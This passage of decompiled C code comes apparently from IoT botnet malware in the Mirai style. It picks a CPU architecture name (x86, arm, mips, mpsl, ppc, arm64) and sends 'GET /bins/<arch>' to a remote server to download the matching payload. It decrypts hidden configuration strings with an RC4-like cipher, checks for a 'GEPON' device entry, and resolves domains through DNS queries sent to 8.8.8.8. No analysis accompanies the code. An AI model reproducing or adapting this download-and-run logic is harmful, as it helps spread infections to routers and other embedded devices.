                              uVar76 = uVar85;
                            } while (uVar52 != 0);
                          }
                          *(undefined1 *)((int)puVar79 + 0x196) = 1;
                          puVar48 = (uint *)((int)puVar82 + 1);
                          if ((uint *)((int)puVar82 + 1) != (uint *)0x0) {
                            puVar48 = puVar82;
                          }
                          if (0 < (int)puVar48) {
                            uVar24 = FUN_0005d1a8(0x1a);
                            *puVar28 = uVar24;
                            if (*piVar60 == 0) {
                              iVar33 = thunk_FUN_0005b8cc(0x19c);
                              puVar79 = &DAT_00015f08;
                              *piVar60 = iVar33;
                              while ((iVar34 = FUN_000615bc(*puVar79,&DAT_0001261f), iVar34 != 0 ||
                                     (iVar34 = FUN_000615bc(puVar79[1],"GEPON"), iVar34 != 0))) {
                                puVar79 = puVar79 + 2;
                              }
                              uVar69 = puVar79[1];
                              *(undefined4 *)(iVar33 + 8) = *puVar79;
                              *(undefined4 *)(iVar33 + 0xc) = uVar69;
                              *(undefined1 *)(*piVar60 + 0x198) = 1;
                            }
                            uVar52 = *puVar74;
                            *(undefined1 *)(iVar25 + 0x431) = 0;
                            if (-1 < (int)uVar52) {
                              FUN_00062d9c();
                            }
                            if (*piVar59 != 0) {
                              thunk_FUN_0005ae1c();
                              *piVar59 = 0;
                              *piVar58 = 0;
                              *puVar57 = 0;
                            }
                            *piVar77 = 0;
                            *puVar74 = 0xffffffff;
                            if (*puVar74 != 0xffffffff) {
                              FUN_00062d9c();
                            }
                            uVar52 = FUN_0005d44c(2,1,0);
                            *puVar74 = uVar52;
                            if (uVar52 != 0xffffffff) {
                              *piVar59 = 0;
                              *piVar58 = 0;
                              *puVar57 = 0;
                              FUN_00061140(puVar66,0,0x404);
                              uVar76 = FUN_0005a8bc(uVar52,3,0);
                              FUN_0005a8bc(uVar52,4,uVar76 | 0x800);
                              *piVar77 = 1;
                              uVar52 = *puVar74;
                              auStack_197e = (undefined1  [2])*puVar28;
                              *puVar64 = DAT_00086858;
                              piStack_197c = (int *)*puVar63;
                              local_1980[0] = '\x02';
                              local_1980[1] = '\0';
                              FUN_0005d0ec(uVar52,local_1980);
                            }
                          }
                          goto LAB_0004bd4c;
                        }
                        goto LAB_0004bd5c;
                      }
                      if (*piVar41 == 0xb) goto LAB_0004b908;
                    }
                    if (-1 < (int)*puVar74) {
                      FUN_00062d9c();
                    }
                    if (*piVar59 != 0) {
                      thunk_FUN_0005ae1c();
                      *piVar59 = 0;
                      *piVar58 = 0;
                      *puVar57 = 0;
                    }
                    if (*piVar60 != 0) {
                      thunk_FUN_0005ae1c();
                      *piVar60 = 0;
                      *pbVar62 = 0;
                    }
                    *piVar77 = 0;
                    *puVar74 = 0xffffffff;
                  }
                }
                else {
                  local_1980[0] = '\0';
                  local_1980[1] = '\0';
                  auStack_197e = (undefined1  [2])0x0;
                  local_278[0] = CONCAT44(local_278[0]._4_4_,4);
                  iVar27 = FUN_0005d154(*puVar74,local_1980,local_278);
                  if (CONCAT22(auStack_197e,CONCAT11(local_1980[1],local_1980[0])) == 0 &&
                      iVar27 == 0) {
                    *piVar77 = 2;
                    *(undefined4 *)(iVar25 + 0x18) = 0;
                  }
                  else {
                    if (-1 < (int)*puVar74) {
                      FUN_00062d9c();
                    }
                    if (*(int *)(iVar25 + 0x424) != 0) {
                      thunk_FUN_0005ae1c();
                      *(int *)(iVar25 + 0x424) = 0;
                      *(undefined4 *)(iVar25 + 0x428) = 0;
                      *(undefined4 *)(iVar25 + 0x42c) = 0;
                    }
                    if (*(int *)(iVar25 + 0x434) != 0) {
                      thunk_FUN_0005ae1c();
                      *(int *)(iVar25 + 0x434) = 0;
                      *(undefined1 *)(iVar25 + 0x430) = 0;
                    }
                    *piVar77 = 0;
                    *puVar74 = 0xffffffff;
                  }
                }
              }
            }
LAB_0004b908:
            uVar97 = CONCAT44(DAT_0008685c,DAT_00086858);
            piVar86 = (int *)((int)piVar86 + 1);
            local_19cc = local_19cc + 0x43c;
            local_19c8 = local_19c8 + 0x43c;
            local_19c4 = local_19c4 + 0x43c;
          } while (piVar86 != (int *)0x200);
        }
      } while( true );
    }
    FUN_00062d9c(DAT_0008321c);
  }
  FUN_0005a88c(0);
  FUN_00060528();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
code_r0x0004c604:
  puVar48 = (uint *)(uVar76 + 5);
  if (uVar76 == 0xfffffffa) goto LAB_00051200;
LAB_0004c610:
  if (2 < uVar52) {
    uVar52 = uVar52 - 3;
    uVar76 = 0;
    do {
      iVar33 = iVar32 + uVar76;
      cVar70 = *(char *)(iVar33 + 0x1c);
      bVar95 = cVar70 == 'v';
      if (bVar95) {
        cVar70 = *(char *)(iVar33 + 0x1d);
      }
      if ((bVar95 && cVar70 == '4') && (*(char *)(iVar33 + 0x1e) == 'l')) {
        if (uVar76 != 0xfffffffc) {
          *piVar61 = 4;
        }
        break;
      }
      uVar76 = uVar76 + 1;
    } while (uVar76 <= uVar52);
    uVar76 = 0;
    do {
      iVar33 = iVar32 + uVar76;
      cVar70 = *(char *)(iVar33 + 0x1c);
      bVar95 = cVar70 == 'v';
      if (bVar95) {
        cVar70 = *(char *)(iVar33 + 0x1d);
      }
      if ((bVar95 && cVar70 == '5') && (*(char *)(iVar33 + 0x1e) == 'l')) {
        if (uVar76 != 0xfffffffc) {
          *piVar61 = 5;
        }
        break;
      }
      uVar76 = uVar76 + 1;
    } while (uVar76 <= uVar52);
    uVar76 = 0;
    do {
      iVar33 = iVar32 + uVar76;
      cVar70 = *(char *)(iVar33 + 0x1c);
      bVar95 = cVar70 == 'v';
      if (bVar95) {
        cVar70 = *(char *)(iVar33 + 0x1d);
      }
      if ((bVar95 && cVar70 == '6') && (*(char *)(iVar33 + 0x1e) == 'l')) {
        if (uVar76 != 0xfffffffc) {
          *piVar61 = 5;
        }
        break;
      }
      uVar76 = uVar76 + 1;
    } while (uVar76 <= uVar52);
    uVar76 = 0;
    do {
      iVar33 = iVar32 + uVar76;
      cVar70 = *(char *)(iVar33 + 0x1c);
      bVar95 = cVar70 == 'v';
      if (bVar95) {
        cVar70 = *(char *)(iVar33 + 0x1d);
      }
      if ((bVar95 && cVar70 == '7') && (*(char *)(iVar33 + 0x1e) == 'l')) {
        if (uVar76 != 0xfffffffc) {
          *piVar61 = 7;
        }
        break;
      }
      uVar76 = uVar76 + 1;
    } while (uVar76 <= uVar52);
  }
  iVar33 = DAT_0008680c;
  if ((int)puVar48 < 1) goto LAB_0004bd4c;
  uVar71 = *puVar55;
  pcVar67 = "x86";
  switch(uVar71) {
  case 3:
    break;
  case 4:
  case 5:
  case 6:
  case 7:
  case 9:
  case 10:
  case 0xb:
  case 0xc:
  case 0xd:
  case 0xe:
  case 0xf:
  case 0x10:
  case 0x11:
  case 0x12:
  case 0x13:
  case 0x15:
  case 0x16:
  case 0x17:
  case 0x18:
  case 0x19:
  case 0x1a:
  case 0x1b:
  case 0x1c:
  case 0x1d:
  case 0x1e:
  case 0x1f:
  case 0x20:
  case 0x21:
  case 0x22:
  case 0x23:
  case 0x24:
  case 0x25:
  case 0x26:
  case 0x27:
switchD_0004c64c_caseD_4:
    pcVar67 = "arm5e";
    break;
  case 8:
    pcVar67 = "mpsl";
    if (*(char *)(iVar25 + 0x41e) == '\x02') {
      pcVar67 = "mips";
    }
    break;
  case 0x14:
    pcVar67 = "ppc";
    break;
  case 0x28:
    pcVar67 = "arm5e";
    if (*piVar61 == 7) {
      pcVar67 = "arm7";
    }
    if (*piVar61 == 4) {
      pcVar67 = "arm4e";
    }
    break;
  default:
    if (uVar71 == 0x3e) {
      pcVar67 = "x64";
    }
    else {
      if (uVar71 != 0xb7) goto switchD_0004c64c_caseD_4;
      pcVar67 = "arm64";
    }
  }
  if (DAT_0008680c != 0) {
    iVar34 = FUN_000615bc(&DAT_00086890,pcVar67);
    if (iVar34 != 0) {
      thunk_FUN_0005ae1c(iVar33);
      DAT_0008680c = 0;
      DAT_00086810 = 0;
      goto LAB_00050864;
    }
LAB_00050d64:
    puVar79 = DAT_000867ec;
    if (*(char *)((int)DAT_000867ec + 0x17e) != '\0') {
      FUN_00039a00(local_1980);
      pbVar92 = (byte *)puVar79[0x5e];
      uVar52 = (uint)*(ushort *)(puVar79 + 0x5f);
      FUN_00036ed0(local_278,local_1980,0x100);
      if (uVar52 != 0) {
        iVar33 = 0;
        uVar85 = 0;
        iVar34 = 0;
        uVar76 = 1;
        do {
          uVar93 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
          iVar33 = (iVar33 + 1) % 0x100;
          bVar51 = *(byte *)((int)local_278 + iVar33);
          uVar85 = bVar51 + uVar85;
          sVar1 = (short)iVar33 + ((ushort)uVar85 & 0xff);
          iVar35 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
          bVar2 = *(byte *)((int)local_278 + iVar35);
          *(undefined1 *)((int)local_278 + iVar33) =
               *(undefined1 *)((int)local_278 + (uVar85 & 0xff));
          iVar34 = (uint)bVar2 + iVar34;
          *(byte *)((int)local_278 + (uVar85 & 0xff)) = bVar51;
          if (-1 < (int)uVar76) {
            uVar93 = uVar76 >> 0x1f | uVar76 << 1;
          }
          uVar52 = uVar52 - 1;
          uVar88 = *(byte *)((int)local_278 +
                            ((uint)*(byte *)((int)local_278 + (iVar34 + uVar85 & 0xff)) +
                             (uint)*(byte *)((int)local_278 + iVar35) & 0xff)) ^ uVar93;
          uVar76 = uVar88 & 0xff;
          *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^ ((byte)(uVar88 << 3) | (byte)(uVar76 >> 5));
          pbVar92 = pbVar92 + 1;
          uVar76 = uVar93;
        } while (uVar52 != 0);
      }
      *(undefined1 *)((int)puVar79 + 0x17e) = 0;
    }
    uVar84 = puVar79[0x5e];
    uVar52 = *puVar74;
    uVar69 = FUN_000617fc(uVar84);
    FUN_0005d2e8(uVar52,uVar84,uVar69);
    FUN_0005d2e8(*puVar74,"\r\n",2);
    puVar79 = DAT_000867ec;
    if (*(char *)((int)DAT_000867ec + 0x17e) == '\0') {
      FUN_00039a00(local_1980);
      pbVar92 = (byte *)puVar79[0x5e];
      uVar52 = (uint)*(ushort *)(puVar79 + 0x5f);
      FUN_00036ed0(local_278,local_1980,0x100);
      if (uVar52 != 0) {
        iVar33 = 0;
        bVar51 = 0;
        cVar70 = '\0';
        uVar76 = 1;
        do {
          iVar33 = (iVar33 + 1) % 0x100;
          cVar3 = *(char *)((int)local_278 + iVar33);
          bVar51 = cVar3 + bVar51;
          sVar1 = (short)iVar33 + (ushort)bVar51;
          iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
          cVar4 = *(char *)((int)local_278 + iVar34);
          *(undefined1 *)((int)local_278 + iVar33) = *(undefined1 *)((int)local_278 + (uint)bVar51);
          cVar70 = cVar4 + cVar70;
          *(char *)((int)local_278 + (uint)bVar51) = cVar3;
          uVar85 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar76) {
            uVar85 = uVar76 >> 0x1f | uVar76 << 1;
          }
          uVar52 = uVar52 - 1;
          uVar93 = *(byte *)((int)local_278 +
                            ((uint)*(byte *)((int)local_278 + (uint)(byte)(cVar70 + bVar51)) +
                             (uint)*(byte *)((int)local_278 + iVar34) & 0xff)) ^ uVar85;
          uVar76 = uVar93 & 0xff;
          *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^ ((byte)(uVar93 << 3) | (byte)(uVar76 >> 5));
          pbVar92 = pbVar92 + 1;
          uVar76 = uVar85;
        } while (uVar52 != 0);
      }
      *(undefined1 *)((int)puVar79 + 0x17e) = 1;
    }
    *piVar77 = 10;
    goto LAB_0004bd4c;
  }
LAB_00050864:
  puVar79 = DAT_000867ec;
  if (*(char *)((int)DAT_000867ec + 0x1e) != '\0') {
    FUN_00039a00(local_1980);
    uVar52 = (uint)*(ushort *)(puVar79 + 7);
    pbVar92 = (byte *)puVar79[6];
    FUN_00036ed0(local_278,local_1980,0x100);
    if (uVar52 != 0) {
      iVar33 = 0;
      uVar85 = 0;
      iVar34 = 0;
      uVar76 = 1;
      do {
        uVar93 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
        iVar33 = (iVar33 + 1) % 0x100;
        bVar51 = *(byte *)((int)local_278 + iVar33);
        uVar85 = bVar51 + uVar85;
        sVar1 = (short)iVar33 + ((ushort)uVar85 & 0xff);
        iVar35 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        bVar2 = *(byte *)((int)local_278 + iVar35);
        *(undefined1 *)((int)local_278 + iVar33) = *(undefined1 *)((int)local_278 + (uVar85 & 0xff))
        ;
        iVar34 = (uint)bVar2 + iVar34;
        *(byte *)((int)local_278 + (uVar85 & 0xff)) = bVar51;
        if (-1 < (int)uVar76) {
          uVar93 = uVar76 >> 0x1f | uVar76 << 1;
        }
        uVar52 = uVar52 - 1;
        uVar88 = *(byte *)((int)local_278 +
                          ((uint)*(byte *)((int)local_278 + (iVar34 + uVar85 & 0xff)) +
                           (uint)*(byte *)((int)local_278 + iVar35) & 0xff)) ^ uVar93;
        uVar76 = uVar88 & 0xff;
        *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^ ((byte)(uVar88 << 3) | (byte)(uVar76 >> 5));
        pbVar92 = pbVar92 + 1;
        uVar76 = uVar93;
      } while (uVar52 != 0);
    }
    *(undefined1 *)((int)puVar79 + 0x1e) = 0;
  }
  pbVar92 = (byte *)puVar79[6];
  if (pbVar92 == (byte *)0x0) {
    FUN_00039a00(local_1980);
    *(undefined1 *)((int)puVar79 + 0x1e) = 1;
  }
  else {
    iVar33 = FUN_0005d1b0(pbVar92,&local_27c);
    FUN_00039a00(local_1980);
    uVar52 = (uint)*(ushort *)(puVar79 + 7);
    FUN_00036ed0(local_278,local_1980,0x100);
    if (uVar52 != 0) {
      iVar34 = 0;
      uVar85 = 0;
      iVar35 = 0;
      uVar76 = 1;
      do {
        iVar34 = (iVar34 + 1) % 0x100;
        bVar51 = *(byte *)((int)local_278 + iVar34);
        uVar85 = bVar51 + uVar85;
        sVar1 = (short)iVar34 + ((ushort)uVar85 & 0xff);
        iVar36 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        bVar2 = *(byte *)((int)local_278 + iVar36);
        *(undefined1 *)((int)local_278 + iVar34) = *(undefined1 *)((int)local_278 + (uVar85 & 0xff))
        ;
        iVar35 = (uint)bVar2 + iVar35;
        *(byte *)((int)local_278 + (uVar85 & 0xff)) = bVar51;
        uVar93 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar76) {
          uVar93 = uVar76 >> 0x1f | uVar76 << 1;
        }
        uVar52 = uVar52 - 1;
        uVar88 = *(byte *)((int)local_278 +
                          ((uint)*(byte *)((int)local_278 + (iVar35 + uVar85 & 0xff)) +
                           (uint)*(byte *)((int)local_278 + iVar36) & 0xff)) ^ uVar93;
        uVar76 = uVar88 & 0xff;
        *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^ ((byte)(uVar88 << 3) | (byte)(uVar76 >> 5));
        pbVar92 = pbVar92 + 1;
        uVar76 = uVar93;
      } while (uVar52 != 0);
    }
    *(undefined1 *)((int)puVar79 + 0x1e) = 1;
    if ((iVar33 == 1) && (iVar33 = FUN_0005d44c(2,1,0), -1 < iVar33)) {
      local_278[0] = CONCAT44(uVar17,uVar16);
      FUN_0005d34c(iVar33,1,0x42,local_278,0x10);
      FUN_0005d34c(iVar33,1,0x43,local_278,0x10);
      local_168[0] = 2;
      local_168[1] = FUN_0005d1a8(0x1f90);
      local_164 = local_27c;
      *puVar29 = 0;
      puVar29[1] = 0;
      iVar34 = FUN_0005d0ec(iVar33,local_168);
      if (iVar34 == 0) {
        uVar69 = FUN_0005e098(local_1980,0xa0,"GET /bins/%s HTTP/1.0\r\nHost: x\r\n\r\n",pcVar67);
        FUN_0005d2e8(iVar33,local_1980,uVar69);
        pcVar50 = (char *)thunk_FUN_0005b8cc(0x80000);
        if (pcVar50 != (char *)0x0) {
          uVar52 = 0;
          do {
            uVar85 = uVar52;
            uVar76 = FUN_0005d288(iVar33,pcVar50 + uVar85,0x80000 - uVar85,0);
            if ((int)uVar76 < 1) {
              FUN_00062d9c(iVar33);
              if ((int)uVar85 < 1) {
                thunk_FUN_0005ae1c(pcVar50);
                goto LAB_00050b8c;
              }
              uVar52 = uVar85;
              if (uVar85 < 4) goto LAB_00050fe4;
              goto LAB_00050c9c;
            }
            uVar52 = uVar76 + uVar85;
          } while ((int)uVar52 < 0x80000);
          FUN_00062d9c(iVar33);
LAB_00050c9c:
          iVar33 = 0;
          do {
            if ((pcVar50[iVar33] == '\r') && (pcVar75 = pcVar50 + iVar33, pcVar75[1] == '\n')) {
              pcVar68 = pcVar75 + 2;
              if (*pcVar68 == '\r') {
                pcVar75 = (char *)(uint)(byte)pcVar75[3];
              }
              if (*pcVar68 == '\r' && pcVar75 == (char *)0xa) {
                uVar52 = (uVar52 - iVar33) - 4;
                pcVar75 = pcVar50 + iVar33 + 4;
                break;
              }
            }
            iVar33 = iVar33 + 1;
            pcVar75 = pcVar50;
          } while (uVar85 + (uVar76 & ~((int)uVar76 >> 0x1f)) + -3 != iVar33);
          if ((0xffff < (int)uVar52) &&
             (DAT_0008680c = thunk_FUN_0005b8cc(uVar52), DAT_0008680c != 0)) {
            FUN_00036ed0(DAT_0008680c,pcVar75,uVar52);
            thunk_FUN_0005ae1c(pcVar50);
            DAT_000868a7 = 0;
            DAT_00086810 = uVar52;
            FUN_0006191c(&DAT_00086890,pcVar67,0x17);
            goto LAB_00050d64;
          }
LAB_00050fe4:
          thunk_FUN_0005ae1c(pcVar50);
          goto LAB_00050b8c;
        }
      }
      FUN_00062d9c(iVar33);
    }
  }
LAB_00050b8c:
  if (-1 < (int)*puVar74) {
    FUN_00062d9c();
  }
  if (*piVar59 != 0) {
    thunk_FUN_0005ae1c();
    *piVar59 = 0;
    *piVar58 = 0;
    *puVar57 = 0;
  }
  if (*piVar60 != 0) {
    thunk_FUN_0005ae1c();
    *piVar60 = 0;
    *pbVar62 = 0;
  }
  *piVar77 = 0;
  *puVar74 = 0xffffffff;
LAB_0004bd4c:
  puVar82 = puVar48;
  if (puVar48 == (uint *)0x0) goto LAB_00051200;
LAB_0004bd5c:
  puVar48 = (uint *)*puVar66;
  if ((int)puVar48 <= (int)puVar82) {
    puVar82 = puVar48;
  }
  uVar52 = (int)puVar48 - (int)puVar82;
  *puVar66 = uVar52;
  FUN_00060ddc(pcVar65,pcVar65 + (int)puVar82,uVar52);
  goto LAB_0004bd84;
LAB_00050ffc:
  iVar34 = 0;
  do {
    if (*(int *)(*local_198c + iVar34 * 4) != 0) {
      thunk_FUN_0005ae1c();
      iVar33 = local_198c[1];
      *(undefined4 *)(*local_198c + iVar34 * 4) = 0;
    }
    iVar34 = iVar34 + 1;
  } while (iVar34 < iVar33);
  if (*local_198c != 0) {
    thunk_FUN_0005ae1c();
  }
  thunk_FUN_0005ae1c(local_198c);
  uVar52 = *puVar74;
  bVar51 = *pbVar62;
  bVar2 = *(byte *)(*piVar60 + 0x198);
  *pbVar62 = bVar51 + 1;
  if ((byte)(bVar51 + 1) == bVar2) {
    if (-1 < (int)uVar52) {
      FUN_00062d9c();
    }
    if (*piVar59 != 0) {
      thunk_FUN_0005ae1c();
      *piVar59 = 0;
      *piVar58 = 0;
      *puVar57 = 0;
    }
    if (*piVar60 != 0) {
      thunk_FUN_0005ae1c();
      *piVar60 = 0;
      *pbVar62 = 0;
    }
    *piVar77 = 0;
    *puVar74 = 0xffffffff;
  }
  else {
    if (-1 < (int)uVar52) {
      FUN_00062d9c();
      *puVar74 = 0xfffffffe;
    }
    if (*piVar59 != 0) {
      thunk_FUN_0005ae1c();
      *piVar59 = 0;
      *piVar58 = 0;
      *puVar57 = 0;
    }
    *puVar74 = 0xffffffff;
    *piVar77 = 0;
    if (*puVar74 != 0xffffffff) {
      FUN_00062d9c();
    }
    uVar52 = FUN_0005d44c(2,1,0);
    *puVar74 = uVar52;
    if (uVar52 != 0xffffffff) {
      *piVar59 = 0;
      *piVar58 = 0;
      *puVar57 = 0;
      FUN_00061140(puVar66,0,0x404);
      uVar76 = FUN_0005a8bc(uVar52,3,0);
      FUN_0005a8bc(uVar52,4,uVar76 | 0x800);
      *piVar77 = 1;
      uVar52 = *puVar74;
      auStack_197e = (undefined1  [2])*puVar28;
      *puVar64 = DAT_00086858;
      piStack_197c = (int *)*puVar63;
      local_1980[0] = '\x02';
      local_1980[1] = '\0';
      FUN_0005d0ec(uVar52,local_1980);
    }
  }
LAB_00051200:
  iVar33 = *piVar77;
LAB_0005120c:
  if (iVar33 == 0) goto LAB_0004b908;
  goto LAB_0004bb50;
}


// ---------------------------------------------------------
// Function: FUN_00051340 @ 00051340
// ---------------------------------------------------------

undefined4 FUN_00051340(int param_1,int *param_2,undefined4 param_3)

{
  byte bVar1;
  ushort uVar2;
  undefined2 uVar3;
  undefined2 uVar4;
  undefined2 uVar5;
  uint uVar6;
  int iVar7;
  undefined4 uVar8;
  byte *pbVar9;
  uint uVar10;
  int iVar11;
  uint uVar12;
  byte *pbVar13;
  uint uVar14;
  int iVar15;
  uint uVar16;
  uint uVar17;
  byte *pbVar18;
  uint uVar19;
  byte *pbVar20;
  int iVar21;
  byte *pbVar22;
  bool bVar23;
  int local_844;
  undefined4 local_840;
  undefined2 local_83c;
  undefined2 local_83a;
  undefined4 local_838;
  undefined4 local_834;
  undefined4 local_830;
  undefined2 local_82a;
  int local_828;
  undefined2 local_824;
  undefined2 local_822;
  byte abStack_820 [1016];
  undefined2 local_428;
  undefined2 local_426;
  undefined2 local_424;
  undefined2 local_422;
  undefined2 local_420;
  undefined2 local_41e;
  byte local_41c [1012];
  undefined4 local_28;
  
  if (param_1 == 0 || param_2 == (int *)0x0) {
    return 0xffffffff;
  }
  *param_2 = 0;
  param_2[1] = 0;
  FUN_00061140(local_41c,0,0x3f4);
  uVar16 = DAT_00086870 ^ DAT_00086880;
  uVar17 = DAT_00086874 ^ DAT_00086884;
  uVar12 = DAT_00086878 ^ DAT_00086868;
  DAT_00086878 = uVar12 ^ DAT_00086870 << 0x11;
  DAT_00086884 = uVar16 << 0xd | uVar17 >> 0x13;
  uVar6 = DAT_00086874 << 0x11;
  DAT_00086874 = DAT_0008687c ^ DAT_0008686c ^ DAT_00086874;
  DAT_0008687c = DAT_0008687c ^ DAT_0008686c ^ (uVar6 | DAT_00086870 >> 0xf);
  uVar6 = DAT_00086880 + DAT_00086868;
  DAT_00086868 = uVar16 ^ DAT_00086868;
  DAT_0008686c = uVar17 ^ DAT_0008686c;
  DAT_00086870 = uVar12 ^ DAT_00086870;
  DAT_00086880 = uVar17 << 0xd | uVar16 >> 0x13;
  uVar3 = FUN_0005d1a8(uVar6 & 0xffff);
  uVar4 = FUN_0005d1a8(0x100);
  iVar21 = 1;
  uVar5 = FUN_0005d1a8(1);
  local_420 = FUN_0005d1a8(0);
  local_422 = 0;
  local_428 = uVar3;
  local_426 = uVar4;
  local_424 = uVar5;
  local_41e = local_420;
  iVar7 = FUN_00060c84(param_1,0xff);
  uVar6 = iVar7 - param_1;
  if (iVar7 == 0) {
    uVar6 = 0xff;
  }
  if (uVar6 == 0) {
LAB_0005156c:
    local_41c[0] = 0;
  }
  else {
    if (*(char *)(param_1 + uVar6 + -1) == '.') {
      uVar6 = uVar6 - 1;
    }
    if (0xfd < uVar6) {
LAB_000514b0:
      local_82a = 0xffff;
      goto LAB_000515a0;
    }
    if (uVar6 == 0) goto LAB_0005156c;
    iVar7 = 0;
    uVar12 = 0;
    do {
      uVar16 = uVar12;
      uVar17 = uVar12;
      if ((int)uVar12 < (int)uVar6) {
        do {
          uVar16 = uVar17;
          if (*(char *)(param_1 + uVar17) == '.') break;
          uVar17 = uVar17 + 1;
          uVar16 = uVar6;
        } while (uVar6 != uVar17);
      }
      if ((uVar16 - uVar12) - 0x40 < 0xffffffc1) goto LAB_000514b0;
      *(byte *)((int)&local_828 + iVar7) = (byte)(uVar16 - uVar12);
      uVar12 = uVar16 + 1;
      iVar7 = iVar7 + 1;
    } while (uVar16 != uVar6);
    FUN_00036ed0(local_41c + 1,param_1,uVar6);
    uVar12 = 0;
    pbVar9 = (byte *)&local_828;
    do {
      bVar1 = *pbVar9;
      local_41c[uVar12] = bVar1;
      iVar21 = uVar12 + bVar1;
      uVar12 = iVar21 + 1;
      pbVar9 = pbVar9 + 1;
    } while (uVar12 < uVar6);
    local_41c[uVar12] = 0;
    if (0x3ef < uVar12) goto LAB_000514b0;
    iVar21 = iVar21 + 2;
  }
  uVar3 = FUN_0005d1a8(param_3);
  *(undefined2 *)(local_41c + iVar21) = uVar3;
  *(undefined2 *)(local_41c + iVar21 + 2) = uVar5;
  local_82a = (undefined2)(iVar21 + 0x10U);
  if ((iVar21 + 0x10U & 0xffff) == 0) {
    return 0xffffffff;
  }
LAB_000515a0:
  iVar7 = FUN_0005d44c(2,1,0);
  if (iVar7 < 0) {
    return 0xffffffff;
  }
  local_83c = 2;
  local_83a = FUN_0005d1a8(0x35);
  local_838 = FUN_0005d1a0(0x8080808);
  local_830 = 0;
  local_834 = 0;
  FUN_0005d0ec(iVar7,&local_83c);
  uVar6 = FUN_0005a8bc(iVar7,3,0);
  FUN_0005a8bc(iVar7,4,uVar6 | 0x800);
  local_840 = 4;
  local_844 = iVar7;
  do {
    iVar21 = FUN_0005daa4(&local_844,1,5000);
    if (iVar21 < 1) {
      FUN_00062d9c(iVar7);
      return 0xffffffff;
    }
    uVar2 = local_840._2_2_;
    if ((local_840 & 0x40000) != 0) {
      local_828 = 0;
      local_28 = 4;
      iVar21 = FUN_0005d154(iVar7,&local_828,&local_28);
      if (iVar21 < 0) {
        return 0xffffffff;
      }
      if (local_828 != 0) {
        return 0xffffffff;
      }
      uVar3 = FUN_0005d1a8(local_82a);
      local_828 = CONCAT22(local_828._2_2_,uVar3);
      iVar21 = FUN_0005d2e8(iVar7,&local_828,2);
      if ((iVar21 < 0) ||
         (iVar21 = FUN_0005d2e8(iVar7,&local_428,local_82a),
         iVar21 == -1 || iVar21 + 1 < 0 != SCARRY4(iVar21,1))) {
        FUN_00062d9c(iVar7);
        return 0xffffffff;
      }
      local_840 = CONCAT22(local_840._2_2_,1);
      uVar2 = local_840._2_2_;
    }
  } while ((uVar2 & 1) == 0);
  uVar6 = FUN_0005d288(iVar7,&local_82a,2,0x4000);
  if (1 < uVar6) {
    uVar8 = FUN_0005d280(local_82a);
    local_82a = (undefined2)uVar8;
    pbVar9 = (byte *)FUN_0005d288(iVar7,&local_828,uVar8,0x4000);
    FUN_00062d9c(iVar7);
    if ((byte *)0xb < pbVar9) {
      uVar6 = FUN_0005d280(local_822);
      if (uVar6 == 0) {
        return 0;
      }
      uVar12 = FUN_0005d280(local_824);
      if (uVar12 == 0) {
        pbVar18 = (byte *)0xc;
      }
      else {
        pbVar13 = (byte *)((int)&local_828 + (int)pbVar9);
        uVar16 = 0;
        pbVar18 = (byte *)0xc;
        bVar23 = true;
        do {
          if ((int)pbVar9 <= (int)pbVar18) {
LAB_00051848:
            if (*param_2 != 0) {
              thunk_FUN_0005ae1c();
            }
            *param_2 = 0;
            param_2[1] = 0;
joined_r0x0005186c:
            if (bVar23) {
              return 0xffffffff;
            }
            break;
          }
          pbVar22 = (byte *)((int)&local_828 + (int)pbVar18);
          pbVar20 = pbVar22;
          while (uVar17 = (uint)*pbVar20, uVar17 != 0) {
            if (0xbf < uVar17) {
              iVar7 = 2;
              if (pbVar20 + 1 < pbVar13) goto LAB_000517fc;
              goto LAB_00051848;
            }
            if (((int)pbVar13 - (int)pbVar20 <= (int)uVar17) ||
               (pbVar20 = pbVar20 + uVar17 + 1, pbVar13 <= pbVar20)) goto LAB_00051848;
          }
          iVar7 = 1;
LAB_000517fc:
          pbVar20 = pbVar20 + (iVar7 - (int)pbVar22);
          if ((int)pbVar20 < 1) goto LAB_00051848;
          pbVar20 = pbVar20 + (int)pbVar18;
          pbVar18 = pbVar20 + 4;
          if (pbVar9 < pbVar18) {
            if (*param_2 != 0) {
              thunk_FUN_0005ae1c();
            }
            *param_2 = 0;
            param_2[1] = 0;
            pbVar18 = pbVar20;
            goto joined_r0x0005186c;
          }
          uVar16 = uVar16 + 1;
          bVar23 = uVar16 < uVar12;
        } while (uVar16 != uVar12);
      }
      pbVar13 = (byte *)((int)&local_828 + (int)pbVar9);
      uVar12 = 0;
      if (uVar6 < 2) {
        uVar6 = 1;
      }
      do {
        if ((int)pbVar9 <= (int)pbVar18) {
LAB_00051abc:
          if (*param_2 != 0) {
            thunk_FUN_0005ae1c();
          }
          *param_2 = 0;
          param_2[1] = 0;
          return 0xffffffff;
        }
        pbVar22 = (byte *)((int)&local_828 + (int)pbVar18);
        pbVar20 = pbVar22;
        while (uVar16 = (uint)*pbVar20, uVar16 != 0) {
          if (0xbf < uVar16) {
            iVar7 = 2;
            if (pbVar20 + 1 < pbVar13) goto LAB_000518f8;
            goto LAB_00051abc;
          }
          if (((int)pbVar13 - (int)pbVar20 <= (int)uVar16) ||
             (pbVar20 = pbVar20 + uVar16 + 1, pbVar13 <= pbVar20)) goto LAB_00051abc;
        }
        iVar7 = 1;
LAB_000518f8:
        if ((int)(pbVar20 + (iVar7 - (int)pbVar22)) < 1) goto LAB_00051abc;
        pbVar18 = pbVar20 + (iVar7 - (int)pbVar22) + (int)pbVar18;
        pbVar20 = pbVar18 + 10;
